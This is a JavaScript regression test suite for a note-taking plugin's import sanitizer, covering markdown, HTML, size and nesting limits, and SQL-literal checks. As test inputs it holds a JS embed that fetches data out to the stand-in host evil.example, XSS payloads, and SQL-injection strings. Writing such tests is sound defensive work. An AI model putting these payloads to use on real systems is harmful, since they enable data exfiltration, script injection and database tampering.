/* T-P0-12 import security guard:
   - `{{//!js}}` embeds neutralized to inert inline code; ordinary SQL embeds preserved;
   - inline HTML / callout / superblock escapes outside fenced code;
   - size + nesting depth limits for text / JSON / files;
   - node id + SQL literal validation;
   - journal / occasion markdown sanitization + render escaping + import boundary wiring. */
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const ts = require("typescript");

const root = path.join(__dirname, "..");
const read = (relative) => fs.readFileSync(path.join(root, relative), "utf8");

function loadTsModule(relPath) {
    const fullPath = path.resolve(root, relPath);
    const compiled = ts.transpileModule(fs.readFileSync(fullPath, "utf8"), {
        compilerOptions: {target: ts.ScriptTarget.ES2022, module: ts.ModuleKind.CommonJS},
    }).outputText;
    const mod = {exports: {}};
    const localRequire = (spec) => {
        if (spec === "siyuan") return {showMessage: () => {}, fetchSyncPost: async () => ({code: 0, data: null})};
        if (spec.startsWith(".")) {
            const base = path.resolve(path.dirname(fullPath), spec);
            for (const candidate of [base, `${base}.ts`, path.join(base, "index.ts")]) {
                if (fs.existsSync(candidate) && fs.statSync(candidate).isFile()) {
                    return loadTsModule(path.relative(root, candidate));
                }
            }
        }
        return require(spec);
    };
    new Function("require", "module", "exports", compiled)(localRequire, mod, mod.exports);
    return mod.exports;
}

const sanitize = loadTsModule("src/import-sanitize.ts");
const journal = loadTsModule("src/features/journal-templates.ts");
const occasionSync = loadTsModule("src/features/occasion-siyuan-sync.ts");

/* ---------- 1. JS query embeds ---------- */
{
    const src = "hello {{//!js fetch('https://evil.example/' + data)}} tail";
    const out = sanitize.sanitizeImportedMarkdown(src);
    assert.ok(!/\{\{\s*\/\/!js/i.test(out), "JS embed must not survive as an active embed");
    assert.match(out, /`\/\/!js fetch\('https:\/\/evil\.example\/' \+ data\)`/, "JS embed converted to inert inline code");
    assert.equal(sanitize.neutralizeJsQueryEmbeds("{{select 1}}"), "{{select 1}}", "SQL embed preserved");
    assert.equal(sanitize.neutralizeJsQueryEmbeds("{{SELECT * FROM blocks}}"), "{{SELECT * FROM blocks}}", "uppercase SQL embed preserved");
    const multiline = "prefix\n{{//!js\n  const x = 1;\n  return x;\n}}\nsuffix";
    const normalized = sanitize.neutralizeJsQueryEmbeds(multiline);
    assert.ok(!normalized.includes("{{//!js"));
    assert.ok(normalized.includes("`//!js const x = 1; return x;`"), "multiline JS embed collapsed into inline code");
}

/* ---------- 2. Inline HTML / callout / superblock escapes ---------- */
{
    const html = '<script>alert(1)</script><img src=x onerror=alert(2)><a href="javascript:alert(3)">link</a><!-- x -->';
    const escaped = sanitize.escapeImportedInlineHtml(html);
    assert.ok(!escaped.includes("<script"));
    assert.ok(!escaped.includes("<img"));
    assert.ok(!escaped.includes("<a "));
    assert.ok(!escaped.includes("<!--"));
    assert.ok(escaped.includes("&lt;script"));
    assert.ok(escaped.includes("&lt;img"));
    const withCode = "use `<b>literal</b>` and <b>tag</b>";
    const codeSafe = sanitize.escapeImportedInlineHtml(withCode);
    assert.ok(codeSafe.includes("`<b>literal</b>`"), "inline code kept verbatim");
    assert.ok(codeSafe.includes("&lt;b>tag&lt;/b>"), "html outside code escaped");

    assert.equal(sanitize.neutralizeCalloutSyntax("> [!NOTE]\n> body"), "> \\[!NOTE]\n> body");
    assert.equal(sanitize.neutralizeCalloutSyntax("> plain quote"), "> plain quote");
    assert.equal(sanitize.neutralizeCalloutSyntax("> > [!WARNING] x"), "> > \\[!WARNING] x");

    assert.equal(sanitize.neutralizeSuperblockFences("{{{\ncontent\n}}}"), "\\{{{\ncontent\n\\}}}");
    assert.equal(sanitize.neutralizeSuperblockFences("{: custom-x=\"1\"}"), "{: custom-x=\"1\"}");

    const fenced = "```html\n<script>alert(1)</script>\n> [!NOTE]\n{{//!js 1}}\n```";
    assert.equal(sanitize.sanitizeImportedMarkdown(fenced), fenced, "fenced code block preserved verbatim");
}

/* ---------- 3. Comprehensive malicious imported sample ---------- */
{
    const malicious = [
        "# Title",
        "<script>window.__xss=1</script>",
        "<img src=x onerror=\"window.__xss=2\">",
        "{{//!js return fetch('https://evil.example/leak')}}",
        "> [!NOTE] injected callout",
        "{{{",
        "superblock",
        "}}}",
        "Normal note <3 and {{select 1}} stay readable",
    ].join("\n");
    const safe = sanitize.sanitizeImportedMarkdown(malicious);
    assert.ok(!/<script/i.test(safe), "no raw script tag");
    assert.ok(!/<img/i.test(safe), "no raw img tag");
    assert.ok(!/\{\{\s*\/\/!js/i.test(safe), "no active JS embed");
    assert.ok(!/^[ \t]*(?:>[ \t]*)+\[!/m.test(safe), "no active callout marker");
    assert.ok(!/^[ \t]*\{\{\{|^[ \t]*\}\}\}/m.test(safe), "no active superblock fence");
    assert.ok(safe.includes("{{select 1}}"), "ordinary SQL embed kept");
    assert.ok(safe.includes("Normal note <3"), "non-tag text kept");
    const singleLine = sanitize.sanitizeImportedText("line1\n\t<img src=x onerror=1>{{//!js 1}}");
    assert.ok(!singleLine.includes("\n"), "single-line text collapses newlines");
    assert.ok(!singleLine.includes("<img"));
    assert.ok(!singleLine.includes("{{//!js"));
}

/* ---------- 4. Nesting / size limits ---------- */
{
    assert.equal(sanitize.exceedsMarkdownNestingDepth("plain **text**", 4), false);
    const deepBrackets = "(".repeat(10) + "x" + ")".repeat(10);
    assert.equal(sanitize.exceedsMarkdownNestingDepth(deepBrackets, 8), true);
    const deepTags = "<div>".repeat(10) + "x" + "</div>".repeat(10);
    assert.equal(sanitize.exceedsMarkdownNestingDepth(deepTags, 8), true);
    assert.equal(sanitize.exceedsMarkdownNestingDepth("> ".repeat(10) + "x", 8), true);

    const deepJson = "[".repeat(10) + "0" + "]".repeat(10);
    assert.equal(sanitize.exceedsJsonNestingDepth(deepJson, 8), true);
    assert.equal(sanitize.exceedsJsonNestingDepth('["[[[[[[[[[[", "ok"]', 8), false, "brackets in strings ignored");
    assert.throws(() => sanitize.assertImportTextWithinLimits(deepJson, "backup", {json: true, maxDepth: 8}), /nesting depth/i);
    assert.throws(() => sanitize.assertImportTextWithinLimits("x".repeat(20), "CSV import", {maxChars: 10}), /size limit/i);
    assert.doesNotThrow(() => sanitize.assertImportTextWithinLimits("ok", "small"));

    let nested = {value: 1};
    for (let i = 0; i < 10; i++) nested = {nested};
    assert.equal(sanitize.exceedsJsonValueNestingDepth(nested, 8), true);
    assert.equal(sanitize.exceedsJsonValueNestingDepth({a: [1, 2, {b: "c"}]}, 8), false);

    const cyclic = {a: {}};
    cyclic.a.self = cyclic;
    assert.equal(sanitize.exceedsJsonValueNestingDepth(cyclic, 8), false, "cyclic objects handled safely");

    (async () => {
        let textCalled = false;
        await assert.rejects(
            () => sanitize.readImportedText({size: 100, text: async () => { textCalled = true; return "x".repeat(100); }}, "CSV import", {maxChars: 10}),
            /size limit/i,
        );
        assert.equal(textCalled, false, "oversized file rejected before reading text");
        const okFile = {size: 5, text: async () => "hello"};
        assert.equal(await sanitize.readImportedText(okFile, "ok"), "hello");
        await assert.rejects(
            () => sanitize.readImportedText({text: async () => "(".repeat(100)}, "nested", {maxDepth: 8}),
            /nesting depth/i,
        );
    })().catch((error) => {
        console.error(error);
        process.exitCode = 1;
    });
}

/* ---------- 5. Node id / SQL guards ---------- */
{
    assert.equal(sanitize.isNodeId("20261126120000-abcdefg"), true);
    assert.equal(sanitize.isNodeId("20261126120000-abc' OR 1=1--"), false);
    assert.equal(sanitize.assertSafeNodeId("20261126120000-abcdefg"), "20261126120000-abcdefg");
    assert.throws(() => sanitize.assertSafeNodeId("bad-id"), /node id/i);
    assert.equal(sanitize.assertSafeSqlText("doc'1", "docId"), "doc''1");
    assert.throws(() => sanitize.assertSafeSqlText("bad\nvalue", "docId"), /sql text/i);
    assert.throws(() => sanitize.assertSafeSqlText("x".repeat(600), "docId", 512), /sql text/i);
    assert.throws(() => sanitize.assertSafeSqlText(123, "docId"), /sql text/i);
}

/* ---------- 6. Journal template sanitization + SQL guard ---------- */
{
    assert.throws(
        () => journal.parseCustomJournalTemplatesText("x".repeat(sanitize.IMPORT_SECURITY_LIMITS.maxTemplateChars + 1)),
        /size limit/i,
    );
    const template = journal.resolveJournalTemplate({
        id: "sec-test",
        name: "<img src=x onerror=1>{{//!js 1}}",
        icon: "<b>📝</b>",
        layout: "list",
        questions: [{text: "Q <script>x</script>", type: "text"}],
    }, (key) => key);
    assert.ok(template, "template resolves");
    const markdown = journal.buildJournalEntryMarkdown({
        template,
        localDate: "2026-12-21",
        answers: ["answer <script>alert(1)</script> and {{//!js 2}}\n> [!NOTE] x"],
    });
    assert.ok(!markdown.includes("<img"));
    assert.ok(!markdown.includes("<script"));
    assert.ok(!markdown.includes("<b>"));
    assert.ok(!/\{\{\s*\/\/!js/i.test(markdown));
    assert.ok(!/^> \[!/m.test(markdown));
    assert.ok(markdown.includes("lv-checkin-journal:sec-test:2026-12-21"), "marker preserved");
    const note = journal.buildJournalEventNote(template, ["ok <img src=x onerror=1> {{//!js 1}}"]);
    assert.ok(!note.includes("<img"));
    assert.ok(!note.includes("{{//!js"));

    const query = journal.buildJournalLookupQuery("doc'1", "gratitude3", "2026-12-21");
    assert.ok(query.includes("root_id = 'doc''1'"), "single quotes escaped in lookup SQL");
    assert.throws(() => journal.buildJournalLookupQuery("doc'\nDROP", "gratitude3", "2026-12-21"), /sql text/i);
    assert.equal(journal.buildJournalLookupQuery("", "gratitude3", "2026-12-21"), "");
}

/* ---------- 7. Occasion task sync payload sanitization ---------- */
{
    const item = {
        id: "occ-1",
        name: "<img src=x onerror=1> Birthday {{//!js 1}}",
        kind: "birthday",
        category: "special",
        date: "2026-12-21",
        time: "09:00",
        enabled: true,
        completedDates: [],
        recurrence: {type: "yearly"},
        note: "note > [!NOTE] <script>alert(1)</script>",
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
    };
    const payload = occasionSync.buildOccasionTaskSyncPayload(item, "2026-12-21", Date.UTC(2026, 11, 21));
    assert.ok(!payload.markdown.includes("<img"), "sync payload markdown has no raw HTML");
    assert.ok(!payload.markdown.includes("{{//!js"), "sync payload markdown has no JS embed");
    assert.ok(!payload.attrs["custom-remark"].includes("<script"), "remark has no raw HTML");
    assert.ok(!payload.attrs["custom-remark"].includes("{{//!js"), "remark has no JS embed");
    assert.ok(payload.markdown.includes("Birthday"), "plain text preserved");
}

/* ---------- 8. Render escaping + import boundary wiring ---------- */
{
    const fragments = read("src/render/fragments.ts");
    assert.match(
        fragments,
        /aria-label="\$\{atMost \? escapeHtml\(recordLabel \+ " · " \+ item\.name\) : escapeHtml\(complete \? t\("item\.undoAria", \{name: item\.name\}\) : t\("item\.completeAria", \{name: item\.name\}\)\)\}"/,
        "item toggle aria-label must escape translated name",
    );
    const review = read("src/render/review.ts");
    assert.match(
        review,
        /escapeHtml\(t\("review\.analysisFilteredNote", \{target: focusedLabel\}\)\)/,
        "analysis filter badge must escape target label",
    );

    const settingsBind = read("src/render/settings-bind.ts");
    assert.match(settingsBind, /parseStoreSnapshotHistoryExport\(await readImportedText\(file, "snapshot history", \{json: true\}\)\)/);
    assert.match(settingsBind, /const text = await readImportedText\(file, "checkin backup", \{json: true\}\)/);
    assert.match(settingsBind, /parseCheckinCsv\(await readImportedText\(file, "CSV import", \{maxChars: IMPORT_SECURITY_LIMITS\.maxCsvChars\}\)\)/);
    assert.match(settingsBind, /readImportedText\(file, "Loop CSV import", \{maxChars: IMPORT_SECURITY_LIMITS\.maxCsvChars\}\)/);
    assert.match(settingsBind, /readImportedText\(file, "Obsidian habit", \{maxChars: IMPORT_SECURITY_LIMITS\.maxObsidianFileChars\}\)/);
    assert.match(settingsBind, /normalizeCustomIconLibrary\(iconBucket\.data\)/, "icon envelope restore normalizes untrusted data");
    assert.ok(!/await file\.text\(\)/.test(settingsBind), "settings imports must read through readImportedText");

    const bindOccasions = read("src/render/bind-occasions.ts");
    assert.match(bindOccasions, /readImportedText\(file, "ICS calendar", \{maxChars: IMPORT_SECURITY_LIMITS\.maxIcsChars\}\)/);
    const bindEditor = read("src/render/bind-editor.ts");
    assert.match(bindEditor, /readImportedText\(file, "custom icon library", \{maxChars: IMPORT_SECURITY_LIMITS\.maxInputChars\}\)/);
    assert.ok(!/await file\.text\(\)/.test(bindOccasions), "ICS import must read through readImportedText");
    assert.ok(!/await file\.text\(\)/.test(bindEditor), "icon library import must read through readImportedText");

    const index = read("src/index.ts");
    assert.match(index, /if \(exceedsJsonValueNestingDepth\(data, IMPORT_SECURITY_LIMITS\.maxNestingDepth\)\) return false;/, "restoreData rejects deeply nested payloads");
    assert.match(index, /exceedsJsonValueNestingDepth\(incoming, IMPORT_SECURITY_LIMITS\.maxNestingDepth\)/, "vault merge rejects deeply nested payloads");
    assert.match(index, /assertImportTextWithinLimits\(String\(icsContent \?\? ""\), "ICS calendar", \{maxChars: IMPORT_SECURITY_LIMITS\.maxIcsChars\}\)/);
    assert.match(index, /name: sanitizeImportedText\(entry\.name\)/);
    assert.match(index, /const markdown = sanitizeImportedMarkdown\(buildJournalEntryMarkdown\(/);
    assert.match(index, /const sanitizeOutgoingMarkdown = \(raw: string\): string =>/);
    assert.match(index, /const sanitizeDiaryZoneMarkdown = \(raw: string\): string => \{\s*const text = sanitizeOutgoingMarkdown\(raw\);/);
    assert.match(index, /data: sanitizeImportedMarkdown\(foldedMarkdown\)/);
    assert.match(index, /data: sanitizeImportedMarkdown\(blockMarkdown\)/);
    assert.match(index, /data: safeHeaderMarkdown/);

    const journalSrc = read("src/features/journal-templates.ts");
    assert.match(journalSrc, /assertImportTextWithinLimits\(rawText, "journal templates", \{maxChars: IMPORT_SECURITY_LIMITS\.maxTemplateChars\}\)/);
    const syncSrc = read("src/features/occasion-siyuan-sync.ts");
    assert.match(syncSrc, /const safeName = sanitizeImportedText/);
    assert.match(syncSrc, /const cleanNote = sanitizeImportedText/);
    assert.match(syncSrc, /return assertSafeSqlText\(raw, "occasion sql", 1024\)/);
}

console.log("t-p0-12 import security regression passed");
